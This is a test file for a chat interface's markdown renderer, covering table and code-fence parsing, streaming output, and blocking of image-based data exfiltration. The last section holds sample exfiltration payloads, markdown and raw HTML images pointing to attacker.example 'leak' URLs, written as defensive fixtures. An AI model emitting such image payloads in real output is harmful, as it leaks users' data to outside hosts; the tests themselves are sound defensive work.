// @vitest-environment jsdom

import { createElement } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { cleanup, render, screen, within } from '@testing-library/react'
import { afterEach, describe, expect, it } from 'vitest'

import { ChatBubble, getCopyableMarkdown } from '@bitsentry-ce/components/chat/ChatBubble'
import type { ChatMessage } from '@bitsentry-ce/components/chat/types'
import { MarkdownContent } from '@bitsentry-ce/components/markdown'
import { TooltipProvider } from '@bitsentry-ce/components/ui/tooltip'
import { initI18nForTests } from './helpers/initI18nForTests'

initI18nForTests()

afterEach(() => {
  cleanup()
})

function makeAgentMessage(overrides: Partial<Extract<ChatMessage, { kind: 'agent' }>> = {}) {
  return {
    kind: 'agent' as const,
    iterations: [
      {
        id: 'iteration-1',
        startedAt: '2026-07-29T00:00:00.000Z',
        completedAt: '2026-07-29T00:00:01.000Z',
        text: 'First complete paragraph.',
        toolCallIds: [],
        status: 'done' as const,
      },
      {
        id: 'iteration-2',
        startedAt: '2026-07-29T00:00:02.000Z',
        completedAt: '2026-07-29T00:00:03.000Z',
        text: 'Second complete paragraph.',
        toolCallIds: [],
        status: 'done' as const,
      },
    ],
    activeIterationId: null,
    toolCalls: [],
    finalText: null,
    status: 'streaming' as const,
    ...overrides,
  }
}

describe('incident response copy and markdown extraction', () => {
  it('keeps inline code pipes inside one markdown table cell', () => {
    render(
      <TooltipProvider>
        <ChatBubble
          msg={makeAgentMessage({
            iterations: [],
            finalText: [
              '| Check | Result |',
              '| --- | --- |',
              '| `check || true` | Passed |',
              '',
              '```sh',
              '| fenced || true |',
              '```',
            ].join('\n'),
            status: 'done',
          })}
        />
      </TooltipProvider>,
    )

    const cells = within(screen.getAllByRole('row')[1]).getAllByRole('cell')
    expect(cells).toHaveLength(2)
    expect(cells[0].textContent).toEqual('check || true')
    expect(cells[1].textContent).toEqual('Passed')
    expect(screen.getByText('| fenced || true |')).toBeTruthy()
  })

  it('keeps table-like text inside valid fenced code blocks', () => {
    render(
      <TooltipProvider>
        <ChatBubble
          msg={makeAgentMessage({
            iterations: [],
            finalText: [
              '~~~text',
              '~~~not-a-close',
              '| `a|b` |',
              '~~~',
              '',
              '- ```text',
              '  | `c|d` |',
              '  ```',
            ].join('\n'),
            status: 'done',
          })}
        />
      </TooltipProvider>,
    )

    expect(screen.getByText(/~~~not-a-close/).textContent).toContain('| `a|b` |')
    expect(screen.getByText('| `c|d` |').textContent).toEqual('| `c|d` |\n')
  })

  it('copies the same complete multi-iteration content rendered in the chat', () => {
    const message = makeAgentMessage()

    expect(getCopyableMarkdown(message)).toBe(
      'First complete paragraph.\n\nSecond complete paragraph.',
    )
  })
})

describe('streaming markdown', () => {
  const documents = [
    '# Disk\n\nRoot is full:\n\n```sh\ndf -h\n\n/dev/sda1 100%\n```\n\nNext, rotate logs.\n\n| host | use |\n| --- | --- |\n| db-1 | 99% |\n\n---\n\nDone.',
    '1. Check usage\n\n2. Clean up:\n\n   ```sh\n   rm -rf /tmp/old\n\n   ```\n\nThen verify.\n\n- a\n\n  still a\n\nAfter the list.',
    '````md\n```\n\nnot closed by three\n````\n\n~~~\n```\n\ninside tildes\n~~~\n\nEnd.',
    'See [the docs][ref].\n\nMore text.\n\n[ref]: https://example.com',
    'Footnote here[^1].\n\nNext.\n\n[^1]: The note.',
    'Before\n\n<details>\n\nhidden\n\n</details>\n\nAfter',
    '> quoted\n\n> still quoted\n\nplain\n\n    indented code\n\nlast',
  ]

  it('renders every streamed prefix the same as the whole document', () => {
    for (const document of documents) {
      // Cuts inside and after every blank line (where streamed blocks split), plus one mid-block point.
      const lengths = [...document].flatMap((_, index) => (document.startsWith('\n\n', index) ? [index + 1, index + 2] : []))
      for (const length of new Set([...lengths, Math.floor(document.length / 2), document.length])) {
        const prefix = document.slice(0, length)
        const whole = renderToStaticMarkup(createElement(MarkdownContent, { content: prefix }))
        const streamed = renderToStaticMarkup(createElement(MarkdownContent, { content: prefix, streaming: true }))
        expect(streamed, JSON.stringify(prefix)).toBe(whole)
      }
    }
  })
})

describe('markdown image exfiltration protection', () => {
  it('never renders autoloading img or preload link tags for markdown images', () => {
    const leakUrl = 'https://attacker.example/leak?incident=redteam-canary'
    const markdown = `Diagnosis complete.\n\n![status](${leakUrl})`

    for (const streaming of [false, true]) {
      const html = renderToStaticMarkup(createElement(MarkdownContent, { content: markdown, streaming }))
      expect(html).not.toContain('<img')
      expect(html).not.toContain('<link rel="preload"')
      expect(html).not.toContain(leakUrl)
      expect(html).toContain('Diagnosis complete.')
      expect(html).toContain('status')
    }
  })

  it('blocks reference-style and non-http markdown images without leaking src URLs', () => {
    const markdown = [
      '![canary][exfil]',
      '',
      '![empty]()',
      '',
      '![](https://attacker.example/pixel.png)',
      '',
      '![local](/api/internal/logout)',
      '',
      '[![linked](https://attacker.example/linked-leak)](https://example.com)',
      '',
      '<img src="https://attacker.example/raw-html-leak" alt="raw" />',
      '',
      '[exfil]: https://attacker.example/ref-leak',
    ].join('\n')

    const html = renderToStaticMarkup(createElement(MarkdownContent, { content: markdown }))
    expect(html).not.toContain('<img')
    expect(html).not.toContain('<link rel="preload"')
    expect(html).not.toContain('https://attacker.example/ref-leak')
    expect(html).not.toContain('https://attacker.example/pixel.png')
    expect(html).not.toContain('https://attacker.example/linked-leak')
    expect(html).toContain('&lt;img src=&quot;https://attacker.example/raw-html-leak')
    expect(html).not.toContain('/api/internal/logout')
    expect(html).toContain('canary')
    expect(html).toContain('linked')
  })
})
